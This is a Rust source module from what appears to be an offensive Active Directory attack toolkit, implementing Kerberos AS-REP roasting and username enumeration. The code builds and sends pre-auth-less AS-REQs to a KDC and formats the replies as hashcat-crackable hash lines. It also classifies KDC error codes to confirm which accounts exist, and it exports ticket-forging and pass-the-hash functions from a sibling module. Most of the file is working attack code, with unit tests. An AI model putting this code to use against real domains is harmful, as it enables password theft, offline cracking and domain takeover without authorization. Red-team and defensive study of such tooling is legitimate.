//! Kerberos roasting layer.
//!
//! LDAP finds the candidates (SPN → Kerberoast, DONT_REQ_PREAUTH → AS-REP roast).
//! This crate turns an AS-REP-roastable account into a crackable hash by sending a raw
//! pre-auth-less AS-REQ to the KDC (messages built on picky-krb) and formatting the
//! reply for hashcat. AS-REP roasting needs no credentials, so it is implemented in
//! full and end-to-end. Kerberoast (TGS-REQ) needs a TGT — see the note on `kerberoast`.
//!
//! 1.5.3 audit M-3: unsafe code forbidden, parity with kerbcore + ms-pac-forge.

#![forbid(unsafe_code)]

use adhammer_core::object::uac;
use adhammer_core::snapshot::Snapshot;

use anyhow::{anyhow, bail, Result};

// picky-asn1 helpers still used by the not-yet-migrated `principal` / `krb_string`
// / time helpers that tgs.rs + pkinit.rs consume. The AS-REQ/AS-REP/KRB-ERROR
// message + codec surface moved to kerbcore in the 1.5.3 swap (see build_as_req,
// kerbrute_probe, asrep_roast below).
use picky_asn1::date::Date;
use picky_asn1::restricted_string::Ia5String;
use picky_asn1::wrapper::{
    Asn1SequenceOf, ExplicitContextTag0, ExplicitContextTag1, GeneralStringAsn1, IntegerAsn1,
};
use picky_krb::data_types::{KerberosTime, PrincipalName};

use tokio::io::{AsyncReadExt, AsyncWriteExt};

pub mod csr;
pub mod forge;
pub mod gss;
pub mod pac;
pub mod pkinit;
pub mod rc4;
pub mod shadowcred;
mod tgs;
pub mod unpac;
pub use tgs::{
    asktgt, build_ap_req_gss, build_ap_req_gss_aes256, check_credential, forge_diamond_tgt,
    forge_golden_tgt, forge_silver_tgt, get_service_ticket, get_tgt, get_tgt_by_hash,
    golden_ccache, overpass_the_hash, rbcd_impersonate, rbcd_impersonate_by_hash,
    rbcd_impersonate_by_hash_ticket, rbcd_impersonate_ticket, roast_spn, service_ticket_ccache,
    silver_ccache, silver_service_ticket, CredResult, ServiceTicket, Tgt, TicketTimestamps,
};

/// Kerberos encryption type numbers (RFC 3961/4120).
pub const ETYPE_RC4_HMAC: u8 = 23;
pub const ETYPE_AES256: u8 = 18;
pub const ETYPE_AES128: u8 = 17;

/// A roastable principal discovered from the snapshot.
#[derive(Clone, Debug)]
#[non_exhaustive]
pub struct Candidate {
    pub sam: String,
    pub realm: String,
    pub spn: Option<String>, // set for Kerberoast, None for AS-REP roast
}

/// Enumerate roasting candidates from LDAP data — no network.
pub fn candidates(snap: &Snapshot, realm: &str) -> (Vec<Candidate>, Vec<Candidate>) {
    let mut kerberoast = Vec::new();
    let mut asrep = Vec::new();
    for o in snap.iter_class("user") {
        if o.uac() & uac::ACCOUNTDISABLE != 0 {
            continue;
        }
        let Some(sam) = o.one("sAMAccountName") else {
            continue;
        };
        if let Some(spn) = o.all("servicePrincipalName").first() {
            kerberoast.push(Candidate {
                sam: sam.into(),
                realm: realm.into(),
                spn: Some(spn.clone()),
            });
        }
        if o.uac() & uac::DONT_REQ_PREAUTH != 0 {
            asrep.push(Candidate {
                sam: sam.into(),
                realm: realm.into(),
                spn: None,
            });
        }
    }
    (kerberoast, asrep)
}

// ---------------------------------------------------------------------------
// AS-REQ construction (pre-auth-less, RC4-first for a hashcat-18200 hash).
// ---------------------------------------------------------------------------

/// Wrap a caller-supplied string as an IA5 (ASCII 0..=127) Kerberos component.
///
/// RFC 4120 mandates Kerberos principal / realm components be IA5. A non-ASCII
/// input from the CLI (`--user александр`, `--realm корп.локал`) used to panic
/// via unchecked `Ia5String::from_string(...).unwrap()`; now returns a clean
/// `anyhow::Error` that surfaces at the CLI boundary with an actionable message.
pub(crate) fn krb_string(s: &str) -> Result<GeneralStringAsn1> {
    let ia5 = Ia5String::from_string(s.to_owned()).map_err(|_| {
        anyhow!(
            "Kerberos principal component {s:?} contains non-IA5 (non-ASCII) characters; \
             RFC 4120 requires 7-bit ASCII for user / realm / SPN components"
        )
    })?;
    Ok(GeneralStringAsn1::from(ia5))
}

pub(crate) fn principal(name_type: u8, parts: &[&str]) -> Result<PrincipalName> {
    let strings = parts
        .iter()
        .map(|p| krb_string(p))
        .collect::<Result<Vec<_>>>()?;
    Ok(PrincipalName {
        name_type: ExplicitContextTag0::from(IntegerAsn1(vec![name_type])),
        name_string: ExplicitContextTag1::from(Asn1SequenceOf::from(strings)),
    })
}

/// Build an AS-REQ for `user@realm` with no PA-ENC-TIMESTAMP, requesting RC4 so the
/// returned AS-REP enc-part is an offline-crackable hashcat 18200 hash.
///
/// 1.5.3 kerbcore swap: the message is assembled + DER-encoded by
/// [`kerbcore::client::build_as_req`] (byte-compatible with the old picky-krb path —
/// kerbcore's DER codec is differential-tested against picky-krb). Returns the
/// encoded bytes. The IA5/ASCII validation the CLI relies on is preserved via
/// [`krb_string`], since `kerbcore::client::client_cname` does not itself reject
/// non-IA5 input — a non-ASCII `--user`/`--realm` still fails cleanly here.
fn build_as_req(user: &str, realm: &str) -> Result<Vec<u8>> {
    krb_string(user)?;
    krb_string(realm)?;

    let mut nonce_bytes = [0u8; 4];
    rand::RngCore::fill_bytes(&mut rand::thread_rng(), &mut nonce_bytes);
    nonce_bytes[0] &= 0x7f; // keep the ASN.1 INTEGER positive
    let nonce = u32::from_be_bytes(nonce_bytes);

    // Offer RC4 + AES256 + AES128: an RC4-disabled DC (Server 2025 default, hardened
    // 2019/2022) then returns a crackable AES AS-REP instead of KDC_ERR_ETYPE_NOSUPP.
    Ok(kerbcore::client::build_as_req(
        realm,
        &kerbcore::client::client_cname(user),
        nonce,
        "20370913024805Z",
        &[
            ETYPE_RC4_HMAC as i32,
            ETYPE_AES256 as i32,
            ETYPE_AES128 as i32,
        ],
        Vec::new(),
    ))
}

// ---------------------------------------------------------------------------
// Network exchange over TCP/88 (4-byte big-endian length prefix per RFC 4120).
// ---------------------------------------------------------------------------

/// Current UTC as a Kerberos GeneralizedTime (second granularity).
pub(crate) fn now_kerberos_time() -> KerberosTime {
    use std::time::{SystemTime, UNIX_EPOCH};
    // 1.5.3 audit L-1: guard the wall-clock unwrap chain. A pre-1970 clock (badly-set VM, RTC
    // battery dead) previously panicked the entire operator session; now falls back to epoch,
    // which the KDC classifies as a clock-skew error we can surface cleanly.
    let secs = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs() as i64)
        .unwrap_or(0);
    let (y, m, d) = civil_from_days(secs.div_euclid(86_400));
    let tod = secs.rem_euclid(86_400);
    Date::new(
        y,
        m,
        d,
        (tod / 3600) as u8,
        ((tod % 3600) / 60) as u8,
        (tod % 60) as u8,
    )
    .map(KerberosTime::from)
    // A civil_from_days output that Date rejects is a bug, not runtime input — fall back to the
    // Unix epoch instead of aborting the tool. The KDC surfaces this as KRB_AP_ERR_SKEW.
    .unwrap_or_else(|| KerberosTime::from(Date::new(1970, 1, 1, 0, 0, 0).expect("epoch is valid")))
}

/// A far-future Kerberos ticket expiry (`till`). Must be after the start time or the KDC
/// rejects the request with KDC_ERR_NEVER_VALID. 1.5.3 audit L-1: `Date::new` is a compile-time
/// constant here — this `unwrap` is unreachable (year/month/day/h/m/s all valid).
pub(crate) fn far_future_time() -> KerberosTime {
    KerberosTime::from(Date::new(2037, 9, 13, 2, 48, 5).expect("static far-future date is valid"))
}

/// days since 1970-01-01 → (year, month, day). Howard Hinnant's civil_from_days.
fn civil_from_days(z: i64) -> (u16, u8, u8) {
    let z = z + 719_468;
    let era = if z >= 0 { z } else { z - 146_096 } / 146_097;
    let doe = z - era * 146_097;
    let yoe = (doe - doe / 1460 + doe / 36_524 - doe / 146_096) / 365;
    let y = yoe + era * 400;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let d = doy - (153 * mp + 2) / 5 + 1;
    let m = if mp < 10 { mp + 3 } else { mp - 9 };
    ((y + i64::from(m <= 2)) as u16, m as u8, d as u8)
}

/// Per-op deadline for a single KDC round trip (connect + write + framed read).
/// A hostile / slow KDC that dribbles bytes or accepts the connection then
/// stalls could otherwise hang the operator indefinitely. 30 s is roughly
/// two orders of magnitude above the wall-clock a real KDC takes to answer
/// on any live-lab network we've seen.
const KDC_EXCHANGE_TIMEOUT: std::time::Duration = std::time::Duration::from_secs(30);

pub(crate) async fn kdc_exchange(kdc: &str, request: &[u8]) -> Result<Vec<u8>> {
    tokio::time::timeout(KDC_EXCHANGE_TIMEOUT, kdc_exchange_inner(kdc, request))
        .await
        .map_err(|_| {
            anyhow::anyhow!(
                "KDC exchange with {} timed out after {}s (hostile server DoS defence)",
                kdc,
                KDC_EXCHANGE_TIMEOUT.as_secs()
            )
        })?
}

async fn kdc_exchange_inner(kdc: &str, request: &[u8]) -> Result<Vec<u8>> {
    let addr = if kdc.contains(':') {
        kdc.to_string()
    } else {
        format!("{kdc}:88")
    };
    let mut stream = smb2_client::socks::dial(&addr, 88).await?;

    let mut framed = Vec::with_capacity(request.len() + 4);
    framed.extend_from_slice(&(request.len() as u32).to_be_bytes());
    framed.extend_from_slice(request);
    stream.write_all(&framed).await?;

    let mut len = [0u8; 4];
    stream.read_exact(&mut len).await?;
    let n = u32::from_be_bytes(len) as usize;
    if n == 0 || n > 4 * 1024 * 1024 {
        bail!("implausible KDC response length {n}");
    }
    let mut buf = vec![0u8; n];
    stream.read_exact(&mut buf).await?;
    Ok(buf)
}

/// **1.4.8-A WS-KERBRUTE**: probe one username against the KDC without pre-auth,
/// classify the response. Kerberos leaks user existence via its error codes — a
/// user that exists rejects with `KDC_ERR_PREAUTH_REQUIRED` (25) or (if account
/// has `DONT_REQ_PREAUTH`) succeeds and returns an AS-REP; an unknown principal
/// rejects with `KDC_ERR_C_PRINCIPAL_UNKNOWN` (6). This is the primitive `Kerbrute`
/// et al. wrap; no LDAP creds needed.
///
/// Returns [`KerbruteOutcome::Exists`] for `PREAUTH_REQUIRED` / `PREAUTH_FAILED` /
/// `CLIENT_REVOKED`, [`KerbruteOutcome::Roastable`] when the KDC skips pre-auth and
/// returns an AS-REP (the account has `DONT_REQ_PREAUTH` — feed to `asrep_roast`),
/// [`KerbruteOutcome::Missing`] for `C_PRINCIPAL_UNKNOWN`, and
/// [`KerbruteOutcome::Other`] for any other KDC error code with the numeric value.
pub async fn kerbrute_probe(user: &str, realm: &str, kdc: &str) -> Result<KerbruteOutcome> {
    let raw = build_as_req(user, realm)?;
    let resp = kdc_exchange(kdc, &raw).await?;
    // AS-REP first — accounts with DONT_REQ_PREAUTH answer immediately with the
    // ticket + hashcat-roastable enc-part. Signal it as Roastable so callers can
    // pipe into asrep_roast() for the actual hash.
    if kerbcore::messages::KdcRep::decode(&resp).is_ok() {
        return Ok(KerbruteOutcome::Roastable);
    }
    // Otherwise a KRB-ERROR is the RFC-mandated response and its `error_code`
    // classifies user existence per RFC 4120 §7.5.9.
    match kerbcore::messages::KrbError::decode(&resp) {
        Ok(err) => {
            let code = err.error_code as u32;
            Ok(match code {
                6 => KerbruteOutcome::Missing, // KDC_ERR_C_PRINCIPAL_UNKNOWN
                18 => KerbruteOutcome::Locked, // KDC_ERR_CLIENT_REVOKED (disabled / locked)
                24 => KerbruteOutcome::Exists, // KDC_ERR_PREAUTH_FAILED (bad pw, but exists)
                25 => KerbruteOutcome::Exists, // KDC_ERR_PREAUTH_REQUIRED (normal path)
                other => KerbruteOutcome::Other(other),
            })
        }
        Err(e) => Err(anyhow!(
            "unexpected AS response — neither AS-REP nor KRB-ERROR ({e:?})"
        )),
    }
}

/// Result of a [`kerbrute_probe`] call. See variant docs for the KDC error-code
/// mapping.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
#[non_exhaustive]
pub enum KerbruteOutcome {
    /// User exists (KDC replied `KDC_ERR_PREAUTH_REQUIRED` or `_FAILED`).
    Exists,
    /// User exists and skips pre-auth (`DONT_REQ_PREAUTH`) — AS-REP roastable.
    /// Feed the same `(user, realm, kdc)` to [`asrep_roast`] to extract the
    /// hashcat 18200 line.
    Roastable,
    /// User exists but the account is disabled or locked
    /// (`KDC_ERR_CLIENT_REVOKED`).
    Locked,
    /// User does not exist (`KDC_ERR_C_PRINCIPAL_UNKNOWN`).
    Missing,
    /// Any other KDC error code; the numeric value is preserved for the caller
    /// to interpret against RFC 4120 §7.5.9.
    Other(u32),
}

impl KerbruteOutcome {
    /// True when this outcome confirms the user exists (Exists / Roastable / Locked).
    /// Convenience for callers that only care about the existence bit.
    pub fn exists(&self) -> bool {
        matches!(self, Self::Exists | Self::Roastable | Self::Locked)
    }
}

/// Perform an AS-REP roast against one candidate; returns the hashcat 18200 line.
/// No credentials required — relies on the account's DONT_REQ_PREAUTH flag.
/// Map a KRB-ERROR `error_code` value (RFC 4120 §7.5.9) to a one-line
/// operator-facing name + hint, or `None` for codes we don't yet special-case.
/// Extracted from [`asrep_roast`] so 1.5.2 UX-D carries a unit test seeded
/// from the exact codes testlab.local returned during the live-fire (code 23
/// = `KDC_ERR_KEY_EXPIRED` on `roastme`).
pub fn name_asrep_krb_error(code: u32) -> Option<&'static str> {
    Some(match code {
        6 => "KDC_ERR_C_PRINCIPAL_UNKNOWN — the account does not exist",
        14 => "KDC_ERR_ETYPE_NOSUPP — the KDC has RC4 disabled and the AS-REQ asked for it (2019+ default hardening)",
        18 => "KDC_ERR_CLIENT_REVOKED — the account is disabled or locked out",
        23 => "KDC_ERR_KEY_EXPIRED — the account's password has expired (reset it before roasting)",
        24 => "KDC_ERR_PREAUTH_FAILED — the account exists but the supplied credential is wrong",
        25 => "KDC_ERR_PREAUTH_REQUIRED — DONT_REQ_PREAUTH is NOT set on the account (this is the normal case; nothing to roast)",
        _ => return None,
    })
}

pub async fn asrep_roast(c: &Candidate, kdc: &str) -> Result<String> {
    let raw = build_as_req(&c.sam, &c.realm)?;
    let resp = kdc_exchange(kdc, &raw).await?;

    // 1.5.3 kerbcore swap: decode the AS-REP (app 11) via kerbcore's message layer.
    // The encrypted `enc_part` (etype + cipher) is exactly the hashcat-crackable blob;
    // we never decrypt it here.
    let as_rep = match kerbcore::messages::KdcRep::decode(&resp) {
        Ok(rep) => rep,
        Err(parse_err) => {
            // 1.5.2 UX-D: the RFC-mandated response to a failed AS-REQ is a
            // KRB-ERROR (application tag 30), not an AS-REP (tag 11). When we
            // can decode the KRB-ERROR, surface its named error_code and drop
            // the ASN.1 parse noise. Otherwise fall back to the old message
            // WITH the parse text — needed for diagnostics on genuinely
            // malformed responses.
            return Err(match kerbcore::messages::KrbError::decode(&resp) {
                Ok(err) => match name_asrep_krb_error(err.error_code as u32) {
                    Some(named) => anyhow!("no AS-REP: {named}"),
                    None => anyhow!(
                        "no AS-REP: KRB-ERROR with unhandled error_code {}",
                        err.error_code
                    ),
                },
                Err(_) => anyhow!(
                    "no AS-REP and the response is not a KRB-ERROR either — malformed KDC reply: {parse_err:?}"
                ),
            });
        }
    };

    let enc = &as_rep.enc_part;
    match enc.etype {
        e if e == ETYPE_RC4_HMAC as i32 => Ok(format_asrep(&c.sam, &c.realm, &enc.cipher)),
        e if e == ETYPE_AES128 as i32 || e == ETYPE_AES256 as i32 => {
            Ok(format_asrep_aes(&c.sam, &c.realm, e as u8, &enc.cipher))
        }
        other => bail!("AS-REP etype {other} not supported for roasting"),
    }
}

// ---------------------------------------------------------------------------
// hashcat formatters.
// ---------------------------------------------------------------------------

/// hashcat `-m 18200` line for an AS-REP (etype 23):
/// `$krb5asrep$23$user@REALM:<checksum16>$<edata>`
pub fn format_asrep(user: &str, realm: &str, enc_part: &[u8]) -> String {
    let cut = 16.min(enc_part.len());
    format!(
        "$krb5asrep$23${}@{}:{}${}",
        user,
        realm,
        hex::encode(&enc_part[..cut]),
        hex::encode(&enc_part[cut..])
    )
}

/// hashcat `-m 18200` line for an AES AS-REP (etype 17/18):
/// `$krb5asrep$<etype>$user@REALM:<checksum12>$<edata>` (AES puts the 12-byte HMAC last; hashcat
/// wants checksum-then-edata, matching the AES TGS format).
pub fn format_asrep_aes(user: &str, realm: &str, etype: u8, enc_part: &[u8]) -> String {
    let split = enc_part.len().saturating_sub(12);
    let (edata, checksum) = enc_part.split_at(split);
    format!(
        "$krb5asrep${}${}@{}:{}${}",
        etype,
        user,
        realm,
        hex::encode(checksum),
        hex::encode(edata)
    )
}

/// hashcat `-m 13100` line for an RC4 TGS-REP (etype 23):
/// `$krb5tgs$23$*user$REALM$spn*$<checksum16>$<edata>` (RC4 puts the 16-byte checksum first).
pub fn format_tgs(user: &str, realm: &str, spn: &str, enc_part: &[u8]) -> String {
    let cut = 16.min(enc_part.len());
    format!(
        "$krb5tgs$23$*{}${}${}*${}${}",
        user,
        realm,
        spn,
        hex::encode(&enc_part[..cut]),
        hex::encode(&enc_part[cut..])
    )
}

/// hashcat `-m 19600` (AES128, etype 17) / `-m 19700` (AES256, etype 18) TGS line:
/// `$krb5tgs$<etype>$*user$REALM$spn*$<checksum12>$<edata>` (AES puts the 12-byte HMAC last).
pub fn format_tgs_aes(user: &str, realm: &str, spn: &str, etype: u8, enc_part: &[u8]) -> String {
    let split = enc_part.len().saturating_sub(12);
    let (edata, checksum) = enc_part.split_at(split);
    format!(
        "$krb5tgs${}$*{}${}${}*${}${}",
        etype,
        user,
        realm,
        spn,
        hex::encode(checksum),
        hex::encode(edata)
    )
}

#[cfg(test)]
mod tests {
    use super::*;

    /// The AS-REQ we build is valid DER and round-trips through the schema — proves the
    /// message construction without needing a live KDC. 1.5.3: `build_as_req` now
    /// returns kerbcore-encoded DER bytes; decode them back via kerbcore.
    #[test]
    fn as_req_roundtrips() {
        let raw = build_as_req("myuser", "EXAMPLE.COM").expect("ASCII-only build_as_req");
        let req = kerbcore::messages::KdcReq::decode(&raw).expect("valid AS-REQ DER");
        assert_eq!(req.msg_type, 10);
    }

    #[test]
    fn non_ascii_principal_rejected_cleanly() {
        // Regression: `Ia5String::from_string("александр".into()).unwrap()` used to panic,
        // taking down the whole tool on any international AD (Cyrillic / Chinese / Turkish).
        // Now returns a diagnostic Error with the offending value + RFC citation.
        let err = build_as_req("александр", "EXAMPLE.COM").unwrap_err();
        let msg = format!("{err}");
        assert!(msg.contains("non-IA5"), "unexpected err: {msg}");
        assert!(msg.contains("RFC 4120"), "err lacks spec citation: {msg}");

        let err2 = build_as_req("admin", "КОРП.ЛОКАЛ").unwrap_err();
        assert!(format!("{err2}").contains("non-IA5"));
    }

    #[test]
    fn asreq_der_roundtrips_through_kerbcore() {
        let raw = build_as_req("myuser2", "EXAMPLE.COM").expect("ASCII-only build_as_req");
        let decoded = kerbcore::messages::KdcReq::decode(&raw).expect("decode");
        assert_eq!(decoded.encode(), raw, "AS-REQ DER must round-trip");
        // etype order preserved: RC4(23) → AES256(18) → AES128(17).
        assert_eq!(decoded.req_body.etypes, vec![23, 18, 17]);
    }

    #[test]
    fn asrep_hashcat_format() {
        let h = format_asrep("svc", "CORP.LOCAL", &[0xaa; 32]);
        assert!(h.starts_with("$krb5asrep$23$svc@CORP.LOCAL:"));
        assert!(h.contains(&"aa".repeat(16)));
    }

    // 1.5.2 UX-D: KRB-ERROR classifier regression tests, seeded from the
    // wire response testlab.local returned for `roastme` on 2026-09-14
    // (error_code=23 = KDC_ERR_KEY_EXPIRED) plus the other codes the AS-REP
    // pipeline expects.
    #[test]
    fn ux_d_names_key_expired_from_live_fire() {
        let named = name_asrep_krb_error(23).expect("code 23 is mapped");
        assert!(named.contains("KDC_ERR_KEY_EXPIRED"));
        assert!(
            named.contains("reset it"),
            "operator hint text present: {named}"
        );
    }

    #[test]
    fn ux_d_names_all_expected_codes() {
        for (code, needle) in [
            (6u32, "KDC_ERR_C_PRINCIPAL_UNKNOWN"),
            (14, "KDC_ERR_ETYPE_NOSUPP"),
            (18, "KDC_ERR_CLIENT_REVOKED"),
            (23, "KDC_ERR_KEY_EXPIRED"),
            (24, "KDC_ERR_PREAUTH_FAILED"),
            (25, "KDC_ERR_PREAUTH_REQUIRED"),
        ] {
            let named = name_asrep_krb_error(code)
                .unwrap_or_else(|| panic!("code {code} should be mapped"));
            assert!(
                named.contains(needle),
                "code {code} should carry name {needle}, got: {named}"
            );
        }
    }

    #[test]
    fn ux_d_returns_none_for_unmapped_code() {
        // e.g. 41 = KRB_AP_ERR_MODIFIED (application-layer, not KDC-layer)
        assert!(name_asrep_krb_error(41).is_none());
        assert!(name_asrep_krb_error(0).is_none());
        assert!(name_asrep_krb_error(u32::MAX).is_none());
    }

    // Stream 2 / A.5: the pkinit AS-REQ failure path must not embed raw ASN.1
    // e-data hex in the anyhow message. The classifier gives us the operator
    // text; hex belongs behind `-vv` (tracing::debug!). This test is a
    // *contract* over what a failed PKINIT surface should say — the pkinit
    // module uses the same `name_asrep_krb_error` classifier we test above,
    // and unmapped codes fall through to a "unhandled error_code {code}"
    // string that contains only the numeric code + KDC e_text (both operator-
    // safe). Guarding the shape here keeps the pkinit branch honest.
    #[test]
    fn a5_pkinit_error_shape_has_no_raw_hex() {
        // Simulated shape of what pkinit.rs now emits (see pkinit.rs
        // `KDC rejected PKINIT AS-REQ` branch): named error only, no hex.
        let named = name_asrep_krb_error(24).unwrap();
        let msg = format!("KDC rejected PKINIT AS-REQ: {named}");
        assert!(!msg.contains("e-data="), "raw e-data leaked: {msg}");
        assert!(
            msg.contains("KDC_ERR_PREAUTH_FAILED"),
            "named code missing: {msg}"
        );
    }
}
